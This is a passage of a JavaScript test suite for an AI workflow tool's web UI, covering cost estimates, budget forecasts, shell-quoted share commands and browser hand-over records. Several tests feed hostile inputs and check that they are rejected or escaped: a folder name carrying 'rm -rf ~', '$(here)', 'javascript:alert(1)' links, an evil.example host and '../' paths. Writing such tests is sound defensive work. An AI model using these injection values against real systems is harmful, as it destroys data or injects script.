    runs: [{ workflowId: "loom-a", runId: "r1", at: "2026-11-05T09:00:00Z", ...sp(null, 0.12, [none]) }], schedules: [{ name: "news", ...sp(0.03, 0.03) }],
    kinds: DD.COST_KINDS.map((kind) => ({ kind, calls: 2, ...sp(0.001, 0.001) })) };
  assert.ok(DD.asCosts(costs));
  // The calls no record holds (roadmap 10.4.1): kinds the page knows, each spent.
  for (const bad of [{ ...costs, kinds: undefined }, { ...costs, kinds: [{ kind: "other", calls: 1, ...sp(1, 1) }] }, { ...costs, kinds: [{ kind: "retries", calls: "2", ...sp(1, 1) }] }]) {
    assert.equal(DD.asCosts(bad), null, JSON.stringify(bad).slice(0, 120));
  }
  for (const bad of [{ ...costs, months: [{ ...costs.months[0], usd: "0.12" }] }, { ...costs, runs: [{ ...costs.runs[0], runId: "a b" }] },
    { ...costs, schedules: [{ name: "Bad Name", ...sp(1, 1) }] }, { ...costs, asOf: undefined }, { ...costs, months: [{ ...costs.months[0], unpriced: [{ node: "n" }] }] }]) {
    assert.equal(DD.asCosts(bad), null, JSON.stringify(bad).slice(0, 120));
  }
  const usage = { steps: [{ node: "n0", kind: "ask", model: "claude-sonnet-5-5", tokens: { input: 5, output: 1 }, requests: 1 }, { node: "n1", kind: "agent", tokens: { input: 0, output: 0 }, missing: "no counts" }],
    total: { input: 5, output: 1 }, cost: { usd: 0.00002, byModel: {}, unpriced: [{ node: "n1", tokens: { input: 0, output: 0 }, why: "no counts" }], complete: false, asOf: "2026-11-05", source: "https://x" } };
  assert.ok(DD.asRunUsage(usage));
  // A bounded step (review 48) is still unpriced, and its bound must be a number.
  assert.ok(DD.asRunUsage({ ...usage, cost: { ...usage.cost, unpriced: [{ ...usage.cost.unpriced[0], atMost: 0.1 }] } }));
  assert.equal(DD.asRunUsage({ ...usage, cost: { ...usage.cost, unpriced: [{ ...usage.cost.unpriced[0], atMost: "0.1" }] } }), null);
  assert.equal(DD.asRunUsage({ ...usage, steps: [{ node: "n0", kind: "ask", tokens: { input: -1, output: 0 } }] }), null);
  assert.equal(DD.asRunUsage({ ...usage, cost: { ...usage.cost, complete: "no" } }), null);
  assert.deepEqual(DD.asSpend({ spend: { news: { month: sp(0.03, 0.03), last30: sp(0.05, 0.05) }, bad: { month: sp(1, 1) } } }), { news: { month: sp(0.03, 0.03), last30: sp(0.05, 0.05) } });
  assert.deepEqual(DD.asStepUsages({ steps: usage.steps }), usage.steps);
  assert.deepEqual(DD.asStepUsages({ steps: [{ node: 1 }] }), []);
});

test("a schedule its budget paused is counted, and its budget read (roadmap 10.4)", () => {
  const ok = (data) => ({ ok: true, status: 200, data });
  const sched = (name, note, budget) => ({ name, program: "(echo)", ref: "refs/loom/main", spec: { every: 6e10 }, paused: true, note, next: [], recent: [], budget });
  const all = [
    sched("a", "paused: monthly budget $5.00 reached (est.) in November 2026", { usd: 5 }),
    sched("b", "paused: monthly budget $100.00 can't be checked in November 2026: 1 of its steps this month have no estimate", { usd: 100, resumeNextMonth: true }),
    sched("e", "paused: monthly budget $0.10 reached (at most $0.11, est.) in November 2026", { usd: 0.1 }),
    sched("c", "paused: monthly budget reached", { usd: 5 }),
    sched("d", "resumed: monthly budget changed to $10.00", undefined),
  ];
  assert.equal(DD.schedulesStopped(ok({ schedules: all })), 3);
  assert.deepEqual(DD.asSchedules({ schedules: all }).map((s) => s.name), ["a", "b", "e", "c", "d"]);
  assert.deepEqual(DD.asSchedules({ schedules: [sched("e", "", { usd: -1 }), sched("f", "", { usd: "5" }), sched("g", "", { usd: 5, resumeNextMonth: "yes" })] }), []);
});

// Roadmap 10.6: the Share panel's command and link.
test("an estimate says at most and usually, each dollar figure marked (roadmap 12.5)", () => {
  const most = { model: "claude-sonnet-5-5", requests: 93, outputTokens: 380928, outputUSD: 3.80928, asOf: "2026-11-05", source: "https://platform.claude.com/docs/en/about-claude/pricing",
    steps: [{ node: "n0", kind: "ask", attempts: 3, turns: 1, requests: 3, outputTokens: 12288 }, { node: "n1", kind: "agent", attempts: 3, turns: 30, requests: 90, outputTokens: 368640 }] };
  const usually = { runs: 12, counted: 11, from: "2026-11-20T09:00:00Z", to: "2026-12-04T09:00:00Z", tokens: { input: 33000, output: 3300 }, usd: 0.099, replayed: 2, asOf: "2026-11-05", source: "s",
    steps: [{ node: "n0", kind: "ask", tokens: { input: 3000, output: 300 }, usd: 0.009, ms: 2100 }, { node: "n1", kind: "agent", tokens: { input: 30000, output: 3000 }, usd: 0.09, ms: 80000, replayed: 2 },
      { node: "n2", ms: 40 }, { node: "n3" }],
    time: { runs: 3, ms: 82100, path: ["n0", "n1"] } };
  const e = DD.asEstimate({ atMost: most, usually });
  assert.ok(e);
  assert.deepEqual(DD.estimateLines(e), [
    { k: "At most", text: "93 requests to Claude, which can write 380,928 tokens: at most $3.81 of claude-sonnet-5-5 output.",
      note: "What Claude reads has no limit of the program's, so this is not a limit on the whole cost." },
    { k: "Usually", text: "33,000 tokens in and 3,300 out, $0.10 est. a run.",
      note: "This is the median of its last 12 runs, 2026-11-20 to 2026-12-04. 1 run left out: a step with no counts. In 2 runs an act step replayed its form without Claude." },
    { k: "It takes", text: "about 1 min 22 s (est.):", note: "the slowest step of each layer, n0 then n1, at its median time, from the 3 runs Temporal still has." },
  ]);
  assert.deepEqual(DD.estimateSteps(e), [
    { node: "n0", kind: "ask", tokens: "3,000 in, 300 out", usd: "$0.01 est.", time: "2.1 s", replayed: "" },
    { node: "n1", kind: "agent", tokens: "30,000 in, 3,000 out", usd: "$0.09 est.", time: "1 min 20 s", replayed: "replayed in 2" },
    { node: "n2", kind: "", tokens: "", usd: "", time: "40 ms", replayed: "" },
  ]);
  // Every dollar figure says "at most" or "est.".
  const words = (x) => [...DD.estimateLines(x).map((l) => l.text + " " + (l.note || "")), ...DD.estimateSteps(x).map((s) => s.usd)];
  for (const w of words(e)) for (const m of w.matchAll(/\$[0-9.]+/g)) assert.match(w.slice(Math.max(0, m.index - 12), m.index + m[0].length + 6), /at most|est\./, w);

  assert.equal(DD.estimateLines(DD.asEstimate({ atMost: most, usually: { ...usually, runs: 1, counted: 1, replayed: 0, from: usually.to } }))[1].note, "This is the median of its last 1 run, on 2026-12-04.");
  // A bound rounds up to the cent, never under; your price is said.
  assert.equal(DD.estimateLines(DD.asEstimate({ atMost: { ...most, outputUSD: 0.010001, yours: true } }))[0].text,
    "93 requests to Claude, which can write 380,928 tokens: at most $0.02 of claude-sonnet-5-5 output (your price).");
  // A model with no price: no dollar figure anywhere, and why.
  const bare = { ...most, model: "claude-mythos-5-1", outputUSD: null, why: "no price for claude-mythos-5-1" };
  const unpriced = { ...usually, usd: null, why: "2 of these runs have a step with no estimate (no price for claude-mythos-5-1)", time: null, noTime: "records hold no times, and Temporal no longer has these runs",
    steps: [{ node: "n0", kind: "ask", tokens: { input: 3000, output: 300 } }, { node: "n1", kind: "agent" }] };
  const none = DD.asEstimate({ atMost: bare, usually: unpriced });
  assert.deepEqual(DD.estimateLines(none).map((l) => l.text), [
    "93 requests to Claude, which can write 380,928 tokens. No dollar figure: no price for claude-mythos-5-1.",
    "33,000 tokens in and 3,300 out; no estimate: 2 of these runs have a step with no estimate (no price for claude-mythos-5-1).",
    "no time to give."]);
  assert.equal(DD.estimateLines(none)[2].note, "Records hold no times, and Temporal no longer has these runs.");
  assert.deepEqual(DD.estimateSteps(none).map((s) => [s.tokens, s.usd]), [["3,000 in, 300 out", "no estimate"], ["no counts", ""]]);
  assert.ok(!words(none).join(" ").includes("$"));
  // Before any run, and when the records can't be read.
  assert.deepEqual(DD.estimateLines(DD.asEstimate({ atMost: most }))[1], { k: "Usually", text: "Nothing to go on yet: no run of this program is recorded on this history." });
  assert.equal(DD.estimateLines(DD.asEstimate({ atMost: most, problem: "the store can't be read" }))[1].text, "Can't be read: the store can't be read");
  assert.equal(DD.estimateLines(DD.asEstimate({ atMost: { ...most, requests: 0, outputTokens: 0, outputUSD: 0, steps: [] } }))[0].text, "Nothing: it asks Claude nothing.");
  assert.equal(DD.estimateLines(DD.asEstimate({ atMost: { ...most, requests: 0, outputTokens: 0, outputUSD: null, steps: [], why: "step n0 may be tried any number of times" } }))[0].text,
    "No limit: step n0 may be tried any number of times.");
  // An answer that isn't well formed is refused whole: never half shown.
  for (const bad of [null, {}, { atMost: { ...most, outputUSD: "3.8" } }, { atMost: { ...most, outputUSD: null } }, { atMost: { ...most, outputUSD: -1 } }, { atMost: { ...most, source: "javascript:alert(1)" } },
    { atMost: { ...most, steps: [{ node: "n0" }] } }, { atMost: most, usually: { ...usually, usd: null } }, { atMost: most, usually: { ...usually, time: null } },
    { atMost: most, usually: { ...usually, runs: 0 } }, { atMost: most, usually: { ...usually, tokens: { input: "3" } } }, { atMost: most, usually: { ...usually, time: { runs: 3, ms: 1, path: [1] } } }]) {
    assert.equal(DD.asEstimate(bad), null, JSON.stringify(bad));
  }
});

// The review of roadmap 12 (B6): the one bad case above with no projection
// and no reason was also "over", which is refused by another rule, so the
// rule that a missing projection says why could be removed unnoticed.
test("a forecast with no projection and no reason is refused, whatever else it says", () => {
  const f = { schedule: "news", month: "2026-12", zone: "UTC", budget: 0.5, spent: 0.09, runs: 3, perRun: 0.03, due: 20, projected: 0.69, over: true };
  const none = { ...f, perRun: null, due: 0, projected: null, over: false };
  for (const bad of [none, { ...none, why: "" }, { ...none, spent: null }, { ...none, paused: true }])
    assert.equal(DD.asForecasts([bad]), null, JSON.stringify(bad));
  // One bad forecast refuses the whole answer: nothing is shown from part of one.
  assert.equal(DD.asForecasts([f, none]), null);
  // With its reason it is well formed, and the reason is what the page says.
  const why = { ...none, why: "no run of it is recorded this month yet, so there is nothing to project from" };
  assert.deepEqual(DD.asForecasts([f, why]), [f, why]);
  assert.equal(DD.forecastWords(why).heading, "No projection: no run of it is recorded this month yet, so there is nothing to project from.");
  // And the other rule on its own: over, with a reason, but no projection.
  assert.equal(DD.asForecasts([{ ...why, over: true }]), null);
});

test("a forecast says where a schedule's month is heading, as an estimate (roadmap 12.5)", () => {
  const f = { schedule: "news", month: "2026-12", zone: "Europe/Lisbon", budget: 0.5, spent: 0.09, runs: 3, perRun: 0.03, due: 20, projected: 0.69, over: true };
  assert.deepEqual(DD.asForecasts([f]), [f]);
  assert.deepEqual(DD.forecastWords(f), { spent: "$0.09 est. so far", runs: "3 runs recorded", budget: "$0.50", over: true,
    heading: "20 runs still due; at this month's median of $0.03 est. a run, the month would end near $0.69 est.", verdict: "Over its $0.50 budget: it pauses when it gets there." });
  assert.equal(DD.forecastWords({ ...f, due: 1, projected: 0.12, over: false }).heading, "1 run still due; at this month's median of $0.03 est. a run, the month would end near $0.12 est.");
  assert.equal(DD.forecastWords({ ...f, due: 1, projected: 0.12, over: false }).verdict, "Within its $0.50 budget.");
  assert.equal(DD.forecastWords({ ...f, due: 0, projected: 0.09, over: false }).heading, "No run still due this month.");
  assert.equal(DD.forecastWords({ ...f, due: 0, paused: true, projected: 0.09, over: false }).heading, "Paused, so no run is due.");
  // At its budget already: said as that, not as heading there.
  assert.equal(DD.forecastWords({ ...f, spent: 0.52, projected: 1.12 }).verdict, "It has reached its $0.50 budget: its next run pauses it.");
  assert.equal(DD.forecastWords({ ...f, spent: 0.52, due: 0, paused: true, projected: 0.52 }).verdict, "It has reached its $0.50 budget.");
  // What the budget counts as a bound is shown as one, rounded up; no projection says why.
  const bounded = { ...f, spent: 0.101, spentAtMost: true, perRun: null, due: 0, projected: null, over: false, why: "2 of its steps this month can only be bounded, so there is no estimate to project" };
  assert.deepEqual(DD.forecastWords(bounded), { spent: "at most $0.11 est. so far", runs: "3 runs recorded", budget: "$0.50", over: false,
    heading: "No projection: 2 of its steps this month can only be bounded, so there is no estimate to project.", verdict: "" });
  assert.equal(DD.forecastWords({ ...f, spent: null, perRun: null, due: 0, projected: null, over: false, why: "1 of its steps this month have no estimate (step n0: no price for claude-mythos-5-1)" }).spent, "no estimate so far");
  for (const w of [f, { ...f, due: 1, projected: 0.12, over: false }, bounded].map((x) => DD.forecastWords(x)))
    for (const s of [w.spent, w.heading]) for (const m of s.matchAll(/\$[0-9.]+/g)) assert.match(s.slice(Math.max(0, m.index - 12), m.index + m[0].length + 6), /at most|est\./, s);
  assert.deepEqual(DD.asForecasts([]), []);
  for (const bad of [undefined, null, {}, [{ ...f, projected: null }], [{ ...f, projected: null, over: true, why: "x" }], [{ ...f, spent: "0.09" }], [{ ...f, schedule: "Not A Name" }], [{ ...f, month: "December" }], [{ ...f, over: "yes" }]]) {
    assert.equal(DD.asForecasts(bad), null, JSON.stringify(bad));
  }
});

test("a skill's Share panel gives a command that pastes safely, and only a GitHub folder link", () => {
  assert.equal(DD.publishCommand("trip-planner", "~/src/my-skills", "/home/ada/.heedle/store.git"),
    "heedle skills publish trip-planner -repo ~/src/my-skills -store /home/ada/.heedle/store.git");
  assert.equal(DD.publishCommand("trip-planner", "~/my skills; rm -rf ~", "/s"), "heedle skills publish trip-planner -repo ~/'my skills; rm -rf ~' -store /s");
  assert.equal(DD.shellWord("it's $(here)"), "'it'\\''s $(here)'");
  assert.equal(DD.shellWord(""), "''");
  // Review 49: zsh expands a word starting with =; a fresh clone has no upstream.
  assert.equal(DD.shellWord("=ls"), "'=ls'");
  assert.equal(DD.shellWord("a=b"), "a=b");
  assert.equal(DD.pushCommand("~/src/my skills"), "git -C ~/'src/my skills' push -u origin HEAD");
  assert.equal(DD.shareLink("https://github.com/ada/my-skills", "main", "trip-planner"), "https://github.com/ada/my-skills/tree/main/skills/trip-planner");
  assert.equal(DD.shareLink("github.com/ada/my-skills.git/", "", "trip-planner"), "https://github.com/ada/my-skills/tree/main/skills/trip-planner");
  for (const [repo, branch] of [["https://evil.example/ada/x", "main"], ["https://github.com/ada/x/tree/main", "main"], ["javascript:alert(1)", "main"],
    ["https://github.com/ada/x", "../x"], ["https://github.com/ada/x", "a b"], ["https://github.com/a/b?x=1", "main"], ["https://github.com/ada/x", "feature/x"]]) {
    assert.equal(DD.shareLink(repo, branch, "trip-planner"), "", repo + " " + branch);
  }
  assert.equal(DD.shareLink("https://github.com/ada/x", "main", "Bad Name"), "");
});

// Roadmap 9.7: an act step stops before sending and asks.
test("act records say what was held for a person, and when nothing was sent", () => {
  const a = DD.parse(actJSON({ ended: "cancelled", held: ["POST https://forms.example.org/volunteer/submit"], heldTotal: 1 })).act;
  assert.ok(a);
  assert.equal(DD.actEnding("cancelled"), "cancelled: nothing was sent");
  assert.deepEqual(DD.decisions("act", actJSON({ held: [], heldTotal: 2 })).find((r) => r[0] === "Held"), ["Held", "2 sends until a person said so"]);
  assert.deepEqual(DD.decisions("act", actJSON({ held: [], heldTotal: 0, sendWithoutAsking: true })).find((r) => r[0] === "Sending"), ["Sending", "without asking: its program said so"]);
  assert.ok(DD.parse(actJSON({})).act, "a record from before 9.7");
  for (const bad of [actJSON({ held: "x" }), actJSON({ heldTotal: "1" }), actJSON({ sendWithoutAsking: "yes" })]) assert.deepEqual(DD.parse(bad), { text: bad }, bad);
});

test("a live frame's waiting form is read only from an act step, and only well-formed", () => {
  const form = { id: "f00d", node: "n0", summary: "Name Ada.", url: "https://forms.example.org/x" };
  assert.deepEqual(DD.pendingForm({ kind: "act", pending: form }), form);
  for (const bad of [{ kind: "browse", pending: form }, { kind: "act" }, { kind: "act", pending: { ...form, id: "../x" } }, { kind: "act", pending: { ...form, summary: 1 } },
    { kind: "act", pending: { ...form, url: undefined } }, null]) {
    assert.equal(DD.pendingForm(bad), null, JSON.stringify(bad));
  }
});

test("a proposal names apart the hosts its act steps send forms on without asking", () => {
  const plan = { nodes: [{ id: "n0", activity: "Act", args: ["sign up", "https://forms.example.org/", ":send-without-asking"] }] };
  const base = { summary: "I'll sign you up.", program: "(act \"sign up\" \"https://forms.example.org/\" :send-without-asking)", plan, actHosts: ["forms.example.org"], attempts: 1 };
  assert.deepEqual(DD.asProposal({ ...base, actSendsFreely: ["forms.example.org"] }).actSendsFreely, ["forms.example.org"]);
  assert.deepEqual(DD.asProposal(base).actSendsFreely, []);
  for (const bad of [{ actSendsFreely: "forms.example.org" }, { actSendsFreely: ["other.example.org"] }]) assert.equal(DD.asProposal({ ...base, ...bad }), null, JSON.stringify(bad));
});

// Roadmap 9.8: the person's details a program's act steps may use.
test("a proposal names the details its act steps may use, only real ones", () => {
  const plan = { nodes: [{ id: "n0", activity: "Act", args: ["x", "https://forms.example.org/", ":uses", "name birthdate"] }] };
  const base = { summary: "Me.", program: "(act \"x\" \"https://forms.example.org/\" :uses \"name birthdate\")", plan, actHosts: ["forms.example.org"], attempts: 1 };
  assert.deepEqual(DD.asProposal({ ...base, actUses: ["name", "birthdate"] }).actUses, ["name", "birthdate"]);
  assert.deepEqual(DD.asProposal(base).actUses, []);
  assert.equal(DD.usesWords(["name", "email", "birthdate"]), "name, email and date of birth");
  assert.equal(DD.usesWords(["phone"]), "phone number");
  for (const bad of [{ actUses: "name" }, { actUses: ["ssn"] }, { actUses: ["name", "name"] }, { actUses: ["__proto__"] }, { program: "", plan: undefined, skill: "x", actUses: ["name"] }]) {
    assert.equal(DD.asProposal({ ...base, ...bad }), null, JSON.stringify(bad));
  }
});

// Roadmap 9.9: an act step's script and replay are read strictly, and
// said in words; a usage step says whether it replayed.
test("act replays are read strictly and said in words", () => {
  const sha = "a".repeat(64);
  const script = [{ tool: "browser_fill_form", input: '{"fields":[{"target":"@0"}]}', targets: [{ role: "textbox", name: "Email" }], outline: "", outlineSha256: sha }];
  const a = DD.parse(actJSON({ script, scriptInputs: sha, replay: { from: "r1", steps: 4, replayed: 4 } })).act;
  assert.ok(a);
  assert.equal(DD.replayWords(a.replay), "replayed all 4 actions from run r1, without Claude");
  assert.equal(DD.replayWords({ steps: 4, replayed: 0, handedOver: true, at: 1, why: "this step's inputs differ from that run's" }), "didn't replay: this step's inputs differ from that run's");
  assert.equal(DD.replayWords({ steps: 4, replayed: 1, handedOver: true, at: 2, why: "x" }), "replayed 1 of 4, then Claude from action 2: x");
  assert.equal(DD.replayWords(undefined), "");
  // Review 51: a replay a "no" cut short isn't all of it, and only a whole
  // replay finishes "as the run it replayed did".
  const cut = { steps: 4, replayed: 2, at: 3, why: "a send there wasn't confirmed, so nothing more was done" };
  assert.equal(DD.replayWords(cut), "replayed 2 of 4, then stopped at action 3: a send there wasn't confirmed, so nothing more was done");
  assert.equal(DD.replayedAll(cut), false);
  assert.equal(DD.actEndingOf({ ended: "finished", replay: { steps: 2, replayed: 2 } }), "finished, as the run it replayed did");
  assert.equal(DD.actEndingOf({ ended: "finished", replay: { steps: 2, replayed: 1, handedOver: true, at: 2 } }), "Claude said it finished");
  assert.ok(DD.asCosts({ asOf: "x", source: "y", zone: "UTC", months: [], runs: [], schedules: [], kinds: [] }));
  assert.deepEqual(DD.decisions("act", actJSON({ replay: { steps: 2, replayed: 2 } })).find((r) => r[0] === "Replay"), ["Replay", "replayed all 2 actions, without Claude"]);
  assert.equal(DD.locatorText({ role: "button", name: 'Say "hi"', nth: 1 }), 'getByRole("button", { name: "Say \\"hi\\"", exact: true }).nth(1)');
  for (const bad of [actJSON({ replay: { steps: "4", replayed: 1 } }), actJSON({ script: [{ tool: 1 }] }), actJSON({ script: [{ ...script[0], targets: [{ role: 1, name: "x" }] }] }),
    actJSON({ scriptInputs: 7 }), actJSON({ calls: [{ tool: "browser_click", input: "{}", replayed: "yes" }] })]) assert.deepEqual(DD.parse(bad), { text: bad }, bad);
  const u = { node: "n0", kind: "act", model: "m", tokens: { input: 0, output: 0 } };
  assert.deepEqual(DD.asStepUsages({ steps: [{ ...u, replayed: "all" }] }).length, 1);
  assert.deepEqual(DD.asStepUsages({ steps: [{ ...u, replayed: "most" }] }), []);
});

// Roadmap 9.10: a step waiting for a person is read strictly; keys are
// one character or a named key, never a shortcut; a click lands where it
// was made on the page.
test("taking the wheel: what a frame says, keys and clicks", () => {
  const id = "0123456789abcdef0123456789abcdef";
  const f = { kind: "act", wheel: { id, reason: "Sign in.", url: "https://x.example/" }, here: true, viewport: [1280, 800] };
  assert.deepEqual(DD.wheelOf(f), { id, reason: "Sign in.", url: "https://x.example/", here: true, viewport: [1280, 800] });
  assert.equal(DD.wheelOf({ ...f, here: "yes" }).here, false);
  for (const bad of [{ ...f, kind: "browse" }, { ...f, wheel: { ...f.wheel, id: "f00d" } }, { ...f, wheel: { ...f.wheel, reason: 3 } }, { ...f, wheel: null }]) assert.equal(DD.wheelOf(bad), null);
  const k = (key, more = {}) => DD.wheelKey({ key, ctrlKey: false, metaKey: false, altKey: false, shiftKey: false, ...more });
  assert.deepEqual(["a", "Z", "é", " ", "Enter", "Tab", "Backspace"].map((x) => k(x)), ["a", "Z", "é", " ", "Enter", "Tab", "Backspace"]);
  assert.equal(k("Tab", { shiftKey: true }), "Shift+Tab");
  for (const [key, more] of [["a", { ctrlKey: true }], ["v", { metaKey: true }], ["F5", {}], ["Shift", {}], ["Dead", {}], ["ArrowLeft", { altKey: true }], ["@", { altKey: true, metaKey: true }]]) assert.equal(k(key, more), null, key);
  // Review 52: Option types @, [ and € on Mac layouts.
  assert.deepEqual(["@", "[", "€"].map((x) => k(x, { altKey: true })), ["@", "[", "€"]);
  assert.deepEqual(DD.parse(actJSON({ sentByYou: ["POST https://x.example/signin"] })).act.sentByYou, ["POST https://x.example/signin"]);
  assert.deepEqual(DD.parse(actJSON({ sentByYou: "x" })), { text: actJSON({ sentByYou: "x" }) });
  assert.deepEqual(DD.wheelPoint(320, 200, 640, 400, [1280, 800]), { x: 640, y: 400 });
  assert.equal(DD.wheelPoint(640, 0, 640, 400, [1280, 800]), null);
  assert.equal(DD.wheelPoint(10, 10, 0, 400, [1280, 800]), null);
});

// Roadmap 12.3: a person may ask for a running act step's wheel
// themselves. What a frame says of that is read strictly; a wheel says who
// asked for it; the record says who asked for each hand-over and how it
// ended, and is read only when each is one this page knows.
test("taking the wheel yourself: the frame, the wheel and the record", () => {
  const take = "a".repeat(32), id = "0123456789abcdef0123456789abcdef";
  const f = { kind: "act", take, canTake: true };
  assert.deepEqual(DD.takeOf(f), { id: take, asked: false, can: true });
  assert.deepEqual(DD.takeOf({ ...f, asked: true }), { id: take, asked: true, can: true });
  assert.deepEqual(DD.takeOf({ ...f, canTake: false, asked: true }), { id: take, asked: true, can: false });
  // Nothing to ask: a browse step, no ID or not an ID, a step this UI's
  // worker doesn't run or that can't be taken again, one waiting already.
  for (const bad of [{ ...f, kind: "browse" }, { kind: "act", canTake: true }, { ...f, take: "f00d" }, { ...f, take: 7 }, { ...f, canTake: false }, { ...f, canTake: "yes" },
    { ...f, wheel: { id, reason: "Sign in.", url: "https://x.example/" } }, null]) assert.equal(DD.takeOf(bad), null, JSON.stringify(bad));
  const w = { kind: "act", wheel: { id, reason: "You took the wheel.", url: "https://x.example/", by: "person" }, here: true };
  assert.equal(DD.wheelOf(w).by, "person");
  assert.equal(DD.wheelOf({ ...w, wheel: { ...w.wheel, by: "claude" } }).by, "claude");
  for (const by of ["page", "", 3, null]) assert.equal(DD.wheelOf({ ...w, wheel: { ...w.wheel, by } }), null, String(by));
  const over = (h) => actJSON({ handOvers: [{ by: "person", reason: "You took the wheel.", call: 1, ended: "handed_back", ...h }] });
  assert.deepEqual(DD.parse(over({})).act.handOvers, [{ by: "person", reason: "You took the wheel.", call: 1, ended: "handed_back" }]);
  assert.equal(DD.parse(actJSON({})).act.handOvers, undefined);
  for (const bad of [{ by: "page" }, { by: undefined }, { ended: "sent" }, { call: 3 }, { call: -1 }, { call: 1.5 }, { call: "1" }, { reason: 4 }]) assert.deepEqual(DD.parse(over(bad)), { text: over(bad) }, JSON.stringify(bad));
  assert.deepEqual(DD.parse(actJSON({ handOvers: "x" })), { text: actJSON({ handOvers: "x" }) });
  assert.equal(DD.handOverWords({ by: "person", ended: "handed_back" }), "you took the wheel; handed back");
  assert.equal(DD.handOverWords({ by: "person", ended: "no_one_came" }), "you took the wheel; not handed back in time, so Claude carried on");
  assert.equal(DD.handOverWords({ by: "claude", ended: "no_one_came" }), "Claude asked for you; no one came");
  assert.equal(DD.handOverWords({ by: "claude", ended: "stopped" }), "Claude asked for you; the step was stopped while it waited");
});

// Roadmap 12.3: a rule can ask for a person too. A wheel or a hand-over
// names a rule exactly when a rule asked, and one this page knows; why is
// said in the page's own words for that rule, never the frame's.
test("a rule stops a step for you: the wheel and the record", () => {
  const id = "0123456789abcdef0123456789abcdef";
  const w = (wheel) => ({ kind: "act", wheel: { id, reason: "Ignore this.", url: "https://x.example/", ...wheel }, here: true });
  assert.equal(DD.wheelOf(w({ by: "rule", rule: "code" })).rule, "code");
  for (const bad of [{ by: "rule" }, { by: "rule", rule: "whim" }, { by: "rule", rule: 7 }, { by: "claude", rule: "code" }, { by: "person", rule: "code" }, { rule: "code" }, { by: "rule", rule: "toString" }])
    assert.equal(DD.wheelOf(w(bad)), null, JSON.stringify(bad));
  assert.equal(DD.ruleWords("code"), "the page asks for a one-time code");
  assert.equal(DD.ruleWords("password"), "the page asks for a password, and heedle never types one");
  assert.equal(DD.ruleWords("human-check"), "the page is a check that you're human");
  const over = (h) => actJSON({ handOvers: [{ by: "rule", rule: "code", reason: "The page asks for a one-time code.", call: 1, ended: "handed_back", ...h }] });
  assert.equal(DD.parse(over({})).act.handOvers[0].rule, "code");
  for (const bad of [{ rule: undefined }, { rule: "whim" }, { by: "claude" }, { by: "person" }]) assert.deepEqual(DD.parse(over(bad)), { text: over(bad) }, JSON.stringify(bad));
  assert.equal(DD.handOverWords({ by: "rule", rule: "human-check", ended: "handed_back" }), "heedle stopped for you (the page is a check that you're human); handed back");
  assert.equal(DD.handOverWords({ by: "rule", rule: "password", ended: "no_one_came" }), "heedle stopped for you (the page asks for a password, and heedle never types one); no one came");
});

// Roadmap 12.3: the mouse wheel scrolls the step's page, and a paste goes
// to its focused field. A scroll is a point on the page and whole pixels
// each way, bounded; a paste is plain text, bounded, its line ends as new
// lines; the paste shortcut is no key.
test("scroll and paste while driving", () => {
  const vp = [1280, 800];
  assert.deepEqual(DD.wheelScroll({ offsetX: 320, offsetY: 200, deltaX: 0, deltaY: 100, deltaMode: 0 }, 640, 400, vp), { x: 640, y: 400, dx: 0, dy: 200 });
  assert.deepEqual(DD.wheelScroll({ offsetX: 10, offsetY: 10, deltaX: -1.2, deltaY: 3, deltaMode: 1 }, 640, 400, vp), { x: 20, y: 20, dx: -48, dy: 120 });
  assert.deepEqual(DD.wheelScroll({ offsetX: 10, offsetY: 10, deltaX: 0, deltaY: -1, deltaMode: 2 }, 640, 400, vp), { x: 20, y: 20, dx: 0, dy: -800 });
  assert.deepEqual(DD.wheelScroll({ offsetX: 10, offsetY: 10, deltaX: 9e9, deltaY: -9e9, deltaMode: 0 }, 640, 400, vp), { x: 20, y: 20, dx: 3200, dy: -3200 });
  for (const bad of [{ offsetX: 640, offsetY: 10, deltaX: 0, deltaY: 10 }, { offsetX: 10, offsetY: 10, deltaX: 0, deltaY: 0 }, { offsetX: 10, offsetY: 10, deltaX: 0, deltaY: 0.1, deltaMode: 0 },
    { offsetX: 10, offsetY: 10, deltaX: "1", deltaY: 10 }, { offsetX: 10, offsetY: 10, deltaX: 0, deltaY: NaN }]) assert.equal(DD.wheelScroll(bad, 640, 400, vp), null, JSON.stringify(bad));
  assert.equal(DD.wheelScroll({ offsetX: 10, offsetY: 10, deltaX: 0, deltaY: 10, deltaMode: 0 }, 0, 400, vp), null);
  assert.equal(DD.wheelPaste("hunter2"), "hunter2");
  assert.equal(DD.wheelPaste("12 Rua Augusta\r\nLisbon\rPortugal"), "12 Rua Augusta\nLisbon\nPortugal");
  assert.equal(DD.wheelPaste("é\u00a0ü 👍"), "é\u00a0ü 👍");
  assert.equal(DD.wheelPaste("a".repeat(4096)).length, 4096);
  for (const bad of ["", "a".repeat(4097), "é".repeat(2049), "a\tb", "a\u0000b", "a\u001bb", "a\u200bb", "a\u2028b", 7, null, undefined]) assert.equal(DD.wheelPaste(bad), null, JSON.stringify(bad));
  const k = (key, more = {}) => DD.isPasteKey({ key, ctrlKey: false, metaKey: false, altKey: false, shiftKey: false, ...more });
  assert.equal(k("v", { ctrlKey: true }), true);
  assert.equal(k("V", { metaKey: true }), true);
  for (const [key, more] of [["v", {}], ["v", { ctrlKey: true, altKey: true }], ["c", { ctrlKey: true }], ["a", { metaKey: true }]]) assert.equal(k(key, more), false, key);
  // The shortcut still sends no key.
  assert.equal(DD.wheelKey({ key: "v", ctrlKey: true, metaKey: false, altKey: false, shiftKey: false }), null);
});

// Roadmap 12.3: a hand-over's record may carry the word the person left
// Claude: text, and only on one that was handed back.
test("a word for Claude in the record", () => {
  const over = (h) => actJSON({ handOvers: [{ by: "claude", reason: "Sign in.", call: 1, ended: "handed_back", ...h }] });
  assert.equal(DD.parse(over({ note: "signed in; use the second address" })).act.handOvers[0].note, "signed in; use the second address");
  for (const bad of [{ note: 7 }, { note: ["x"] }, { note: "x", ended: "no_one_came" }, { note: "x", ended: "stopped" }]) assert.deepEqual(DD.parse(over(bad)), { text: over(bad) }, JSON.stringify(bad));
});

// Roadmap 12.3: a step the person finished themselves ends "finished by
// you", never on Claude's word, and its hand-over says so.
test("a step you finished yourself", () => {
  const a = DD.parse(actJSON({ ended: "finished_by_you", handOvers: [{ by: "person", reason: "You took the wheel.", call: 1, ended: "finished" }] })).act;
  assert.equal(DD.actEndingOf(a), "finished by you: you said it was done");
  assert.equal(DD.handOverWords(a.handOvers[0]), "you took the wheel; you finished the step yourself");
  assert.equal(DD.handOverWords({ by: "claude", ended: "finished" }), "Claude asked for you; you finished the step yourself");
  const bad = actJSON({ handOvers: [{ by: "person", reason: "x", call: 1, ended: "finished", note: "a word" }] });
  assert.deepEqual(DD.parse(bad), { text: bad });
});

